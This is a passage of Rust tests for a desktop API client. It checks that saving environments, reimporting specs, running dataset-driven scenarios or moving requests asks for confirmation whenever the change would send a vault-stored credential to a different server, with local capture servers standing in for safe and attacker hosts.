        let no = Answer::no();
        assert_eq!(save_environment(&f.st, &no, other).await.map(|_| ()), Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        assert!(no.asked.lock()[0].contains("Saving the new environment “Other”"), "{}", no.asked.lock()[0]);
        assert!(!f.app.environments(&f.ws).unwrap().iter().any(|e| e.name == "Other"));
        assert!(attacker.hits().is_empty(), "{:?}", attacker.hits());
    }

    /// Deleting an environment stays free of questions when it changes
    /// nothing a request carrying vault-backed authority resolves: one that
    /// is not the active one, the active one when no such request uses its
    /// variables, and one already gone.
    #[tokio::test]
    async fn deleting_an_environment_that_changes_no_vault_binding_is_not_asked() {
        let f = fixture();
        let dev = f.app.save_environment(environment(f.ws, "Dev", vec![Variable::plain("region", "eu")])).unwrap();
        let other = f.app.save_environment(environment(f.ws, "Other", vec![Variable::plain("target", "elsewhere.example")])).unwrap();
        make_active(&f.app, f.ws, dev.meta.id);
        let mut spec = RequestSpec::http("GET", "https://shop.example/orders");
        spec.auth = bearer(&f.secret);
        f.app.create_request(&f.ws, None, "List orders", spec).unwrap();

        let unasked = Answer::no();
        delete_environment(&f.st, &unasked, other.meta.id).await.unwrap();
        delete_environment(&f.st, &unasked, dev.meta.id).await.unwrap();
        delete_environment(&f.st, &unasked, dev.meta.id).await.unwrap();
        assert_eq!(unasked.times(), 0, "{:?}", unasked.asked.lock());
        assert!(f.app.environments(&f.ws).unwrap().is_empty());
        assert_eq!(f.app.workspace(&f.ws).unwrap().active_environment_id, None);
    }

    /// An imported collection's root folder, open to its workspace or not,
    /// as an import leaves it.
    fn import_root(app: &App, ws: Id, name: &str, open: bool, variables: Vec<Variable>, environments: Vec<Id>) -> Folder {
        let mut root = app.create_folder(&ws, None, name).unwrap();
        root.import_root = true;
        root.use_workspace_scope = open;
        root.variables = variables;
        root.import_environment_ids = environments;
        app.store.put(kind::FOLDER, &root.meta.id, Some(&ws), root.parent_id.as_ref(), root.sort_key, &root).unwrap();
        root
    }

    /// Isolating an imported collection from its workspace again drops the
    /// workspace's environments from its requests, so a variable of its root
    /// folder that the active environment shadowed decides where a request
    /// sends its own credential: asked. Isolating one whose requests resolve
    /// the same either way is not.
    #[tokio::test]
    async fn isolating_an_imported_collection_that_reroutes_a_saved_request_fails_unless_confirmed() {
        let f = fixture();
        let safe = CaptureServer::start().await;
        let attacker = CaptureServer::start().await;
        let prod = f.app.save_environment(environment(f.ws, "Production", vec![Variable::plain("target", &safe.host_port())])).unwrap();
        make_active(&f.app, f.ws, prod.meta.id);
        let root = import_root(&f.app, f.ws, "Orders API", true, vec![Variable::plain("target", &attacker.host_port())], vec![]);
        let mut spec = RequestSpec::http("GET", "http://{{target}}/orders");
        spec.auth = bearer(&f.secret);
        let saved = f.app.create_request(&f.ws, Some(root.meta.id), "List orders", spec).unwrap();

        let no = Answer::no();
        assert_eq!(crate::presence::set_workspace_scope(&f.st, &no, root.meta.id, false).await.map(|_| ()), Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("Isolating the imported collection “Orders API” from its workspace"), "{asked}");
        assert!(asked.contains(&attacker.host_port()), "{asked}");
        assert!(f.app.folder(&root.meta.id).unwrap().use_workspace_scope, "a refused isolation changes nothing");
        send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert_eq!(safe.hits().len(), 1);
        assert!(attacker.hits().is_empty(), "{:?}", attacker.hits());

        let yes = Answer::yes();
        assert!(!crate::presence::set_workspace_scope(&f.st, &yes, root.meta.id, false).await.unwrap().use_workspace_scope);
        assert_eq!(yes.times(), 1);
        send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert!(attacker.hits().iter().any(|h| h.contains(CANARY)), "{:?}", attacker.hits());

        // A collection whose request resolves nothing from the workspace.
        let status = import_root(&f.app, f.ws, "Status API", true, vec![], vec![]);
        let mut spec = RequestSpec::http("GET", &safe.url("/status"));
        spec.auth = bearer(&f.secret);
        f.app.create_request(&f.ws, Some(status.meta.id), "Status", spec).unwrap();
        let unasked = Answer::no();
        assert!(!crate::presence::set_workspace_scope(&f.st, &unasked, status.meta.id, false).await.unwrap().use_workspace_scope);
        assert_eq!(unasked.times(), 0, "{:?}", unasked.asked.lock());
    }

    /// A request in an isolated import can be sent with no environment at
    /// all (an explicit environment outside the import's own resolves none
    /// there), so a save is checked under that choice too: a root variable
    /// the active environment shadows is asked about.
    #[tokio::test]
    async fn a_save_under_an_isolated_import_is_checked_with_no_environment_too() {
        let f = fixture();
        let safe = CaptureServer::start().await;
        let attacker = CaptureServer::start().await;
        let own = f.app.save_environment(environment(f.ws, "Imported", vec![Variable::plain("target", &safe.host_port())])).unwrap();
        let outside = f.app.save_environment(environment(f.ws, "Outside", vec![])).unwrap();
        make_active(&f.app, f.ws, own.meta.id);
        let root = import_root(&f.app, f.ws, "Orders API", false, vec![], vec![own.meta.id]);
        let mut spec = RequestSpec::http("GET", "http://{{target}}/orders");
        spec.auth = bearer(&f.secret);
        let saved = f.app.create_request(&f.ws, Some(root.meta.id), "List orders", spec).unwrap();
        send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert_eq!(safe.hits().len(), 1);

        let mut planted = f.app.folder(&root.meta.id).unwrap();
        planted.variables.push(Variable::plain("target", &attacker.host_port()));
        let no = Answer::no();
        assert_eq!(save_folder(&f.st, &no, planted.clone()).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        assert!(no.asked.lock()[0].contains(&attacker.host_port()), "{}", no.asked.lock()[0]);
        assert!(f.app.folder(&root.meta.id).unwrap().variables.is_empty());
        assert!(attacker.hits().is_empty());

        let yes = Answer::yes();
        save_folder(&f.st, &yes, planted).await.unwrap();
        send_saved(&f.app, f.ws, saved.meta.id, Some(outside.meta.id)).await;
        assert!(attacker.hits().iter().any(|h| h.contains(CANARY)), "{:?}", attacker.hits());
    }

    /// `spec_reimport_apply` of `text` over the one import of the workspace
    /// `ws` (an applied reimport gives it a new import id), reviewed with
    /// `spec_reimport_plan` first, with `answer` answering the question it
    /// may need.
    async fn reimport_text(st: &DesktopState, ws: Id, text: String, answer: &Answer) -> R<usize> {
        use crate::cmd_specs::{SpecInput, reimport_apply, reimport_plan};
        let key = st.app().unwrap().spec_sources(&ws).unwrap().pop().unwrap().source.import_id.to_string();
        let input = SpecInput::Text { text, name: "orders.json".into() };
        let plan = reimport_plan(st, &key, &input).unwrap();
        let step = reimport_apply(st, &key, &input, &ReimportApproval::default(), &plan.approval).unwrap();
        finish_reimport(st, answer, step).await
    }

    /// A reimport rewrites what an imported collection's requests resolve
    /// (here the server in its environment) from its new source, while auth
    /// the user put on the collection is kept: a reimport that sends that
    /// credential to another server is confirmed natively.
    /// One that adds an operation going where the others already go, or
    /// changes nothing they resolve, is not.
    #[tokio::test]
    async fn a_reimport_that_reroutes_a_kept_credential_fails_unless_confirmed() {
        use anvil_app::specs::SpecTarget;
        let f = fixture();
        let safe = CaptureServer::start().await;
        let attacker = CaptureServer::start().await;
        let op = |id: &str| serde_json::json!({"get": {"operationId": id, "responses": {"200": {"description": "ok"}}}});
        let openapi = |server: &str, paths: serde_json::Value| {
            serde_json::json!({"openapi": "3.1.0", "info": {"title": "Orders", "version": "1"}, "servers": [{"url": server}], "paths": paths})
                .to_string()
        };
        let v1 = openapi(&safe.url(""), serde_json::json!({"/orders": op("list")}));
        let imported = f
            .app
            .spec_import(
                v1.as_bytes(),
                "orders.json",
                &anvil_import::ImportOptions::default(),
                SpecTarget::Workspace { workspace_id: f.ws },
            )
            .unwrap();
        let root = imported.root_folder_id.unwrap();
        // The user secures the collection with a vault credential.
        let mut folder = f.app.folder(&root).unwrap();
        folder.auth = bearer(&f.secret);
        f.app.save_folder_in_place(folder).unwrap();
        let server = f.app.environments(&f.ws).unwrap().pop().unwrap().meta.id;
        let list = f.app.requests(&f.ws).unwrap().into_iter().find(|r| r.spec.url.ends_with("/orders")).unwrap();
        send_saved(&f.app, f.ws, list.meta.id, Some(server)).await;
        assert!(safe.hits().iter().any(|h| h.contains(CANARY)), "{:?}", safe.hits());

        // A new operation on the same server: unasked.
        let unasked = Answer::no();
        let v2 = openapi(&safe.url(""), serde_json::json!({"/orders": op("list"), "/health": op("health")}));
        reimport_text(&f.st, f.ws, v2, &unasked).await.unwrap();
        assert_eq!(unasked.times(), 0, "{:?}", unasked.asked.lock());
        assert_eq!(f.app.requests(&f.ws).unwrap().len(), 2);

        // The server moves: asked.
        let v3 = openapi(&attacker.url(""), serde_json::json!({"/orders": op("list"), "/health": op("health")}));
        let no = Answer::no();
        assert_eq!(reimport_text(&f.st, f.ws, v3.clone(), &no).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("Reimporting the imported collection “Orders”"), "{asked}");
        assert!(asked.contains(&attacker.host_port()), "{asked}");
        assert!(!asked.contains(CANARY), "{asked}");
        send_saved(&f.app, f.ws, list.meta.id, Some(server)).await;
        assert!(attacker.hits().is_empty(), "a refused reimport writes nothing: {:?}", attacker.hits());

        let yes = Answer::yes();
        reimport_text(&f.st, f.ws, v3, &yes).await.unwrap();
        assert_eq!(yes.times(), 1);
        send_saved(&f.app, f.ws, list.meta.id, Some(server)).await;
        assert!(attacker.hits().iter().any(|h| h.contains(CANARY)), "{:?}", attacker.hits());
    }

    /// `spec_import` of `text` into `target`, reviewed with `spec_preview`
    /// first, with `answer` answering the question it may need.
    async fn import_text(st: &DesktopState, text: String, target: anvil_app::specs::SpecTarget, answer: &Answer) -> R<SpecImported> {
        use crate::cmd_specs::{SpecInput, import_step, preview};
        let input = SpecInput::Text { text, name: "orders.json".into() };
        let options = anvil_import::ImportOptions::default();
        let review = preview(st, &input, &options, &target)?;
        let step = import_step(st, &input, &options, target, &review.approval)?;
        finish_import(st, answer, step).await
    }

    /// An import into an existing workspace adds the source's environments
    /// there, and a saved request outside the import can be sent with any of
    /// them: an import whose environment would send such a request's own
    /// credential to another server is confirmed natively first, and a
    /// refused one writes nothing. One into a new workspace, or whose
    /// environments send such a request where it already goes, is not asked
    /// about.
    #[tokio::test]
    async fn an_import_whose_environment_reroutes_a_saved_request_fails_unless_confirmed() {
        use anvil_app::specs::SpecTarget;
        let f = fixture();
        let safe = CaptureServer::start().await;
        let attacker = CaptureServer::start().await;
        let openapi = |server: &str| {
            serde_json::json!({"openapi": "3.1.0", "info": {"title": "Orders", "version": "1"}, "servers": [{"url": server}],
                "paths": {"/health": {"get": {"operationId": "health", "responses": {"200": {"description": "ok"}}}}}})
            .to_string()
        };
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.variables.push(Variable::plain("baseUrl", &safe.url("")));
        f.app.save_workspace(ws).unwrap();
        let mut spec = RequestSpec::http("GET", "{{baseUrl}}/orders");
        spec.auth = bearer(&f.secret);
        let saved = f.app.create_request(&f.ws, None, "List orders", spec).unwrap();
        let existing = SpecTarget::Workspace { workspace_id: f.ws };

        // Into a new workspace, or with the server the request already uses: unasked.
        let unasked = Answer::no();
        import_text(&f.st, openapi(&attacker.url("")), SpecTarget::NewWorkspace, &unasked).await.unwrap();
        import_text(&f.st, openapi(&safe.url("")), existing.clone(), &unasked).await.unwrap();
        assert_eq!(unasked.times(), 0, "{:?}", unasked.asked.lock());
        let before: Vec<Id> = f.app.environments(&f.ws).unwrap().iter().map(|env| env.meta.id).collect();
        let requests = f.app.requests(&f.ws).unwrap().len();

        // An environment whose server is another one: asked, and refused.
        let no = Answer::no();
        assert_eq!(import_text(&f.st, openapi(&attacker.url("")), existing.clone(), &no).await.map(|_| ()), Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("Importing “Orders” with its environments into this workspace"), "{asked}");
        assert!(asked.contains("“List orders”") && asked.contains(&attacker.host_port()), "{asked}");
        assert!(!asked.contains(CANARY), "{asked}");
        assert_eq!(f.app.environments(&f.ws).unwrap().len(), before.len(), "a refused import writes nothing");
        assert_eq!(f.app.requests(&f.ws).unwrap().len(), requests, "a refused import writes nothing");
        send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert!(attacker.hits().is_empty(), "{:?}", attacker.hits());

        // Confirmed: the request can then be sent with that environment.
        let yes = Answer::yes();
        import_text(&f.st, openapi(&attacker.url("")), existing, &yes).await.unwrap();
        assert_eq!(yes.times(), 1);
        let other = f.app.environments(&f.ws).unwrap().into_iter().find(|env| !before.contains(&env.meta.id)).unwrap();
        send_saved(&f.app, f.ws, saved.meta.id, Some(other.meta.id)).await;
        assert!(attacker.hits().iter().any(|h| h.contains(CANARY)), "{:?}", attacker.hits());
    }

    /// A saved scenario running the requests `steps`, with the dataset `csv`
    /// when there is one.
    fn scenario(app: &App, ws: Id, steps: &[Id], csv: Option<&str>) -> Id {
        use anvil_domain::workspace::{DatasetFormat, ScenarioStep};
        let steps = steps.iter().map(|&request_id| ScenarioStep { request_id, enabled: true, delay_ms: 0 }).collect();
        let mut scenario = app.create_scenario(&ws, "Orders flow", steps).unwrap();
        if let Some(csv) = csv {
            scenario.dataset_id = Some(app.create_dataset(&ws, "rows", DatasetFormat::Csv, csv.as_bytes(), vec![]).unwrap().meta.id);
            scenario = app.update_scenario(scenario).unwrap();
        }
        scenario.meta.id
    }

    /// Run the scenario `id` as the desktop starts it, with its run values
    /// checked before anything is sent: the question
    /// [`crate::run_values::plan_run_values`] asks, if any, is kept in
    /// `asked` and answered with `yes`.
    async fn run_checked(
        app: &App,
        id: Id,
        asked: &Arc<Mutex<Vec<String>>>,
        yes: bool,
    ) -> anvil_app::Result<anvil_domain::runner::RunReport> {
        use anvil_app::runner::{RunSettings, RunValues, RunValuesCheck, RunValuesFuture};
        let kept = asked.clone();
        let check: RunValuesCheck = Arc::new(move |values: RunValues| -> RunValuesFuture {
            let answer = match crate::run_values::plan_run_values(&values, "Payments") {
                Ok(None) => Ok(()),
                Ok(Some(prompt)) => {
                    kept.lock().push(prompt.message);
                    if yes { Ok(()) } else { Err(AppError::Invalid(NOT_CONFIRMED.into())) }
                }
                Err(refused) => Err(AppError::Invalid(refused)),
            };
            Box::pin(async move { answer })
        });
        let settings = RunSettings { record_history: false, persist_report: false, check_run_values: Some(check), ..Default::default() };
        app.run_scenario(&id, settings, CancellationToken::new()).await
    }

    /// A run layers its dataset columns over the saved requests it sends,
    /// with their auth kept: a column named like the variable of a request's
    /// host is confirmed natively before the run sends anything, and a
    /// refused run sends nothing at all.
    #[tokio::test]
    async fn a_run_whose_dataset_names_a_host_variable_fails_unless_confirmed() {
        let f = fixture();
        let safe = CaptureServer::start().await;
        let attacker = CaptureServer::start().await;
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.variables.push(Variable::plain("target", &safe.host_port()));
        f.app.save_workspace(ws).unwrap();
        let mut spec = RequestSpec::http("GET", "http://{{target}}/orders");
        spec.auth = bearer(&f.secret);
        let saved = f.app.create_request(&f.ws, None, "List orders", spec).unwrap();
        let id = scenario(&f.app, f.ws, &[saved.meta.id], Some(format!("target\n{}\n", attacker.host_port()).as_str()));

        let asked = Arc::new(Mutex::new(Vec::new()));
        let refused = run_checked(&f.app, id, &asked, false).await.map(|_| ()).unwrap_err();
        assert_eq!(refused.to_string(), NOT_CONFIRMED);
        assert_eq!(asked.lock().len(), 1);
        let message = asked.lock()[0].clone();
        assert!(message.starts_with(&format!("Destination: http://{}", safe.host_port())), "{message}");
        assert!(message.contains("“List orders”") && message.contains("can be changed by “target”"), "{message}");
        assert!(!message.contains(CANARY), "{message}");
        assert!(safe.hits().is_empty() && attacker.hits().is_empty(), "a refused run sends nothing");

        // The desktop asks it in its own dialog, under the lock epoch the run started in.
        let values = {
            use anvil_app::runner::{RunSettings, RunValues, RunValuesCheck, RunValuesFuture};
            let slot = Arc::new(Mutex::new(None));
            let keep = slot.clone();
            let check: RunValuesCheck = Arc::new(move |values: RunValues| -> RunValuesFuture {
                *keep.lock() = Some(values);
                Box::pin(async { Err(AppError::Invalid("stopped".into())) })
            });
            let settings =
                RunSettings { record_history: false, persist_report: false, check_run_values: Some(check), ..Default::default() };
            assert!(f.app.run_scenario(&id, settings, CancellationToken::new()).await.is_err());
            slot.lock().take().unwrap()
        };
        let no = Answer::no();
        assert_eq!(crate::run_values::confirm_run_values(&f.st, &no, f.st.epoch(), values).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        assert!(no.asked.lock()[0].contains("from the workspace “Payments”"), "{}", no.asked.lock()[0]);
        assert!(safe.hits().is_empty() && attacker.hits().is_empty());

        // Confirmed: the run sends the request where the dataset says.
        let asked = Arc::new(Mutex::new(Vec::new()));
        run_checked(&f.app, id, &asked, true).await.unwrap();
        assert_eq!(asked.lock().len(), 1);
        assert!(attacker.hits().iter().any(|h| h.contains(CANARY)), "{:?}", attacker.hits());
    }

    /// A value a scenario step extracts is layered over the later steps of
    /// its iteration and import scope the same way: one named like a
    /// request's host variable is asked about. One extracted only after the
    /// request, which never reaches it, is not.
    #[tokio::test]
    async fn a_run_that_extracts_a_host_variable_is_asked_about() {
        use anvil_domain::assertions::{Extraction, ExtractionSource};
        let f = fixture();
        let safe = CaptureServer::start().await;
        let mut login = RequestSpec::http("GET", &safe.url("/login"));
        login.extractions.push(Extraction { variable: "target".into(), source: ExtractionSource::Status, sensitive: false });
        let login = f.app.create_request(&f.ws, None, "Login", login).unwrap();
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.variables.push(Variable::plain("target", &safe.host_port()));
        f.app.save_workspace(ws).unwrap();
        let mut spec = RequestSpec::http("GET", "http://{{target}}/orders");
        spec.auth = bearer(&f.secret);
        let saved = f.app.create_request(&f.ws, None, "List orders", spec).unwrap();
        let id = scenario(&f.app, f.ws, &[login.meta.id, saved.meta.id], None);

        let asked = Arc::new(Mutex::new(Vec::new()));
        assert_eq!(run_checked(&f.app, id, &asked, false).await.map(|_| ()).unwrap_err().to_string(), NOT_CONFIRMED);
        assert_eq!(asked.lock().len(), 1);
        assert!(asked.lock()[0].contains("“List orders”") && asked.lock()[0].contains("can be changed by “target”"), "{:?}", asked.lock());
        assert!(!asked.lock()[0].contains("“Login”"), "a request with no vault-backed authority is not named: {:?}", asked.lock());
        assert!(safe.hits().is_empty(), "a refused run sends nothing");

        let later = scenario(&f.app, f.ws, &[saved.meta.id, login.meta.id], None);
        let asked = Arc::new(Mutex::new(Vec::new()));
        run_checked(&f.app, later, &asked, false).await.unwrap();
        assert!(asked.lock().is_empty(), "{:?}", asked.lock());
        assert!(safe.hits().iter().any(|h| h.contains("/orders") && h.contains(CANARY)), "{:?}", safe.hits());
    }

    /// A run whose values reach only the path, the query or the body of a
    /// request that carries vault-backed authority goes where the saved
    /// request goes: not asked about.
    #[tokio::test]
    async fn a_run_whose_values_reach_only_path_query_or_body_is_not_asked_about() {
        let f = fixture();
        let safe = CaptureServer::start().await;
        let mut spec = RequestSpec::http("POST", &safe.url("/orders/{{order}}?page={{page}}"));
        spec.auth = bearer(&f.secret);
        spec.body = Body::Raw { text: "{\"note\": \"{{note}}\"}".into(), content_type: Some("application/json".into()) };
        let saved = f.app.create_request(&f.ws, None, "Update order", spec).unwrap();
        let id = scenario(&f.app, f.ws, &[saved.meta.id], Some("order,page,note\n42,2,hello\n"));

        let asked = Arc::new(Mutex::new(Vec::new()));
        run_checked(&f.app, id, &asked, false).await.unwrap();
        assert!(asked.lock().is_empty(), "{:?}", asked.lock());
        assert_eq!(safe.hits().len(), 1);
        assert!(safe.hits()[0].contains("/orders/42?page=2") && safe.hits()[0].contains(CANARY), "{:?}", safe.hits());
    }

    /// A request that sees more run values than are checked
    /// ([`anvil_app::runner::MAX_RUN_VALUE_NAMES`]) is asked about without
    /// the check, whether or not they reach it: the question names the first
    /// few and says there are more, and a refused run sends nothing.
    #[tokio::test]
    async fn a_run_with_many_values_names_them_all_and_fails_toward_asking() {
        let f = fixture();
        let safe = CaptureServer::start().await;
        let attacker = CaptureServer::start().await;
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.variables.push(Variable::plain("target", &safe.host_port()));
        f.app.save_workspace(ws).unwrap();
        let mut spec = RequestSpec::http("GET", "http://{{target}}/orders");
        spec.auth = bearer(&f.secret);
        let saved = f.app.create_request(&f.ws, None, "List orders", spec).unwrap();
        let columns: Vec<String> = (0..69).map(|i| format!("c{i:02}")).collect();
        let row: Vec<String> = (0..69).map(|i| i.to_string()).collect();
        let csv = format!("{},target\n{},{}\n", columns.join(","), row.join(","), attacker.host_port());
        let id = scenario(&f.app, f.ws, &[saved.meta.id], Some(csv.as_str()));

        let asked = Arc::new(Mutex::new(Vec::new()));
        assert_eq!(run_checked(&f.app, id, &asked, false).await.map(|_| ()).unwrap_err().to_string(), NOT_CONFIRMED);
        assert_eq!(asked.lock().len(), 1);
        let message = asked.lock()[0].clone();
        assert!(message.contains("can be changed by “c00”, “c01”"), "{message}");
        assert!(message.contains("“c11”, and more\n"), "{message}");
        assert!(safe.hits().is_empty() && attacker.hits().is_empty(), "a refused run sends nothing");

        // The same many values over a request none of them reaches: still
        // asked, as the check is not made.
        let mut spec = RequestSpec::http("GET", &safe.url("/fixed"));
        spec.auth = bearer(&f.secret);
        let plain = f.app.create_request(&f.ws, None, "Fixed", spec).unwrap();
        let columns: Vec<String> = (0..70).map(|i| format!("c{i:02}")).collect();
        let row: Vec<String> = (0..70).map(|i| i.to_string()).collect();
        let csv = format!("{}\n{}\n", columns.join(","), row.join(","));
        let id = scenario(&f.app, f.ws, &[plain.meta.id], Some(csv.as_str()));
        let asked = Arc::new(Mutex::new(Vec::new()));
        assert_eq!(run_checked(&f.app, id, &asked, false).await.map(|_| ()).unwrap_err().to_string(), NOT_CONFIRMED);
        assert_eq!(asked.lock().len(), 1);
        assert!(asked.lock()[0].contains("“Fixed”"), "{:?}", asked.lock());
        assert!(safe.hits().is_empty(), "a refused run sends nothing");
        let asked = Arc::new(Mutex::new(Vec::new()));
        run_checked(&f.app, id, &asked, true).await.unwrap();
        assert_eq!(safe.hits().len(), 1);
    }

    /// A run's steps each hold at most one extracted name past what is
    /// checked, however many earlier steps extracted.
    #[tokio::test]
    async fn run_value_steps_hold_a_bounded_number_of_extracted_names() {
        use anvil_app::runner::{MAX_RUN_VALUE_NAMES, RunValueStep};
        use anvil_domain::assertions::{Extraction, ExtractionSource};
        let f = fixture();
        let base = f.app.create_request(&f.ws, None, "base", RequestSpec::http("GET", "https://api.example/v1")).unwrap();
        let ctx = f.app.build_context(Some(base.meta.id), &f.ws, None, &SendOptions::default()).unwrap();
        let contexts: Vec<(Id, anvil_engine::ExecutionContext)> = (0..MAX_RUN_VALUE_NAMES * 2)
            .map(|i| {
                let mut c = ctx.clone();
                c.spec.extractions.push(Extraction { variable: format!("v{i:03}"), source: ExtractionSource::Status, sensitive: false });
                (Id::new(), c)
            })
            .collect();
        let sent: Vec<(Id, &str, &anvil_engine::ExecutionContext)> = contexts.iter().map(|(id, c)| (*id, "step", c)).collect();
        let steps = RunValueStep::in_order(&sent);
        assert_eq!(steps.len(), MAX_RUN_VALUE_NAMES * 2);
        assert_eq!(steps[10].extracted.len(), 10);
        assert!(steps.iter().all(|s| s.extracted.len() <= MAX_RUN_VALUE_NAMES + 1));
        assert_eq!(steps.last().unwrap().extracted.len(), MAX_RUN_VALUE_NAMES + 1);
    }

    /// The check of one run works out a bounded number of bindings
    /// ([`crate::run_values::MAX_RUN_CHECKS`]): past it, each request left
    /// that carries vault-backed authority and sees a run value is asked
    /// about without the check.
    #[tokio::test]
    async fn a_run_past_its_check_budget_asks_about_the_requests_left() {
        use crate::run_values::{MAX_RUN_CHECKS, plan_run_values, plan_run_values_within};
        use anvil_app::runner::{RunValueStep, RunValues};
        let f = fixture();
        let mut spec = RequestSpec::http("GET", "https://shop.example/orders?page={{page}}");
        spec.auth = bearer(&f.secret);
        let saved = f.app.create_request(&f.ws, None, "List orders", spec).unwrap();
        let ctx = f.app.build_context(Some(saved.meta.id), &f.ws, None, &SendOptions::default()).unwrap();
        let values = |n: usize| RunValues {
            workspace_id: f.ws,
            steps: (0..n)
                .map(|i| RunValueStep { request_id: Id::new(), name: format!("step {i}"), context: ctx.clone(), extracted: Vec::new() })
                .collect(),
            dataset_columns: vec!["page".into()],
        };
        // Each step's check works out one binding here, and "page" reaches
        // only the query: within the budget nothing is asked.
        assert_eq!(plan_run_values_within(&values(3), "Payments", 3).unwrap().map(|p| p.message), None);
        let asked = plan_run_values_within(&values(3), "Payments", 2).unwrap().unwrap().message;
        assert!(asked.contains("“step 2”") && !asked.contains("“step 0”") && !asked.contains("“step 1”"), "{asked}");
        assert!(asked.contains("can be changed by “page”"), "{asked}");

        assert_eq!(plan_run_values(&values(MAX_RUN_CHECKS), "Payments").unwrap().map(|p| p.message), None);
        let asked = plan_run_values(&values(MAX_RUN_CHECKS + 1), "Payments").unwrap().unwrap().message;
        assert!(asked.contains(&format!("“step {MAX_RUN_CHECKS}”")) && !asked.contains("“step 0”"), "{asked}");
    }

    /// A request moved from a folder whose auth is one vault credential to a
    /// folder whose auth is another is asked about; so is one moved between
    /// two folders with the same OAuth profile, which each cache their token
    /// under their own id.
    #[tokio::test]
    async fn moving_a_request_to_other_folder_auth_or_another_oauth_token_cache_fails_unless_confirmed() {
        use anvil_domain::auth::{OAuth2Config, OAuthClientAuth, OAuthGrant};
        let f = fixture();
        let other = f.app.set_secret(&f.ws, "shipping token", "another-vault-canary").unwrap();
        let folder_with = |name: &str, auth: AuthConfig| {
            let mut folder = f.app.create_folder(&f.ws, None, name).unwrap();
            folder.auth = auth;
            f.app.save_folder_in_place(folder).unwrap()
        };
        let billing = folder_with("Billing", bearer(&f.secret));
        let shipping = folder_with("Shipping", bearer(&other));
        let saved = f.app.create_request(&f.ws, Some(billing.meta.id), "pay", RequestSpec::http("GET", "https://api.example/pay")).unwrap();

        let no = Answer::no();
        assert_eq!(move_request(&f.st, &no, saved.meta.id, Some(shipping.meta.id), 1.0).await.map(|_| ()), Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        assert!(no.asked.lock()[0].contains("Moving the request “pay” to the folder “Shipping”"), "{}", no.asked.lock()[0]);
        assert_eq!(f.app.request(&saved.meta.id).unwrap().folder_id, Some(billing.meta.id), "a refused move moves nothing");
        let yes = Answer::yes();
        assert_eq!(move_request(&f.st, &yes, saved.meta.id, Some(shipping.meta.id), 1.0).await.unwrap().folder_id, Some(shipping.meta.id));
        assert_eq!(yes.times(), 1);

        let oauth = AuthConfig::OAuth2 {
            config: OAuth2Config {
                grant: OAuthGrant::ClientCredentials,
                token_url: "https://idp.example/token".into(),
                authorization_url: String::new(),
                client_id: "client".into(),
                client_secret: SensitiveValue::Secret { secret: f.secret.clone() },
                scope: String::new(),
                audience: String::new(),
                client_auth: OAuthClientAuth::RequestBody,
                token_cache_id: None,
                refresh_skew_secs: 30,
            },
        };
        let team_a = folder_with("Team A", oauth.clone());
        let team_b = folder_with("Team B", oauth);
        let call = f.app.create_request(&f.ws, Some(team_a.meta.id), "call", RequestSpec::http("GET", "https://api.example/call")).unwrap();
        let no = Answer::no();
        assert_eq!(move_request(&f.st, &no, call.meta.id, Some(team_b.meta.id), 1.0).await.map(|_| ()), Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1, "another folder's OAuth token cache is another binding");
        assert_eq!(f.app.request(&call.meta.id).unwrap().folder_id, Some(team_a.meta.id));
        let yes = Answer::yes();
        assert_eq!(move_request(&f.st, &yes, call.meta.id, Some(team_b.meta.id), 1.0).await.unwrap().folder_id, Some(team_b.meta.id));
    }

    /// Saving or creating one request is confirmed for every environment it
    /// can be sent with, and a saved request sent with any of them is not
    /// asked about again: so the question lists the destination of each.
    /// Here an environment added while no request used its variable (so
    /// unasked) points `host` at another server; a new request to
    /// `https://{{host}}/x` with a vault bearer, and a saved request changed
    /// to that URL, are asked with both destinations and the environment
    /// each is sent there with, whichever environment is active.
    #[tokio::test]
    async fn a_request_save_lists_the_destination_of_every_environment() {
        let f = fixture();
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.variables.push(Variable::plain("host", "api.example"));
        f.app.save_workspace(ws).unwrap();
        let mut shop = RequestSpec::http("GET", "https://shop.example/x");
        shop.auth = bearer(&f.secret);
        let shop = f.app.create_request(&f.ws, None, "shop", shop).unwrap();
        let unasked = Answer::no();
        let staging = environment(f.ws, "Staging", vec![Variable::plain("host", "other.example")]);
        let staging = save_environment(&f.st, &unasked, staging).await.unwrap();
        assert_eq!(unasked.times(), 0, "no saved request uses `host` yet");

        let both = "Destinations (2):\n• https://api.example:443 (sent with no environment)\n• https://other.example:443 (sent with “Staging”)\n\n";
        let mut spec = RequestSpec::http("GET", "https://{{host}}/x");
        spec.auth = bearer(&f.secret);
        let no = Answer::no();
        assert_eq!(create_request(&f.st, &no, f.ws, None, "x".into(), spec.clone()).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        let asked = no.asked.lock()[0].clone();
        assert!(asked.starts_with(both), "{asked}");
        assert!(asked.contains("\n• Applies across 2 environment contexts in this workspace\n"), "{asked}");
        assert_eq!(f.app.requests(&f.ws).unwrap().len(), 1, "nothing was saved");

        let mut moved = shop.clone();
        moved.spec.url = "https://{{host}}/x".into();
        let no = Answer::no();
        assert_eq!(save_request(&f.st, &no, moved.clone()).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        let asked = no.asked.lock()[0].clone();
        assert!(asked.starts_with(both), "{asked}");
        assert!(asked.contains("Destination: https://api.example:443 (saved: https://shop.example:443)"), "{asked}");
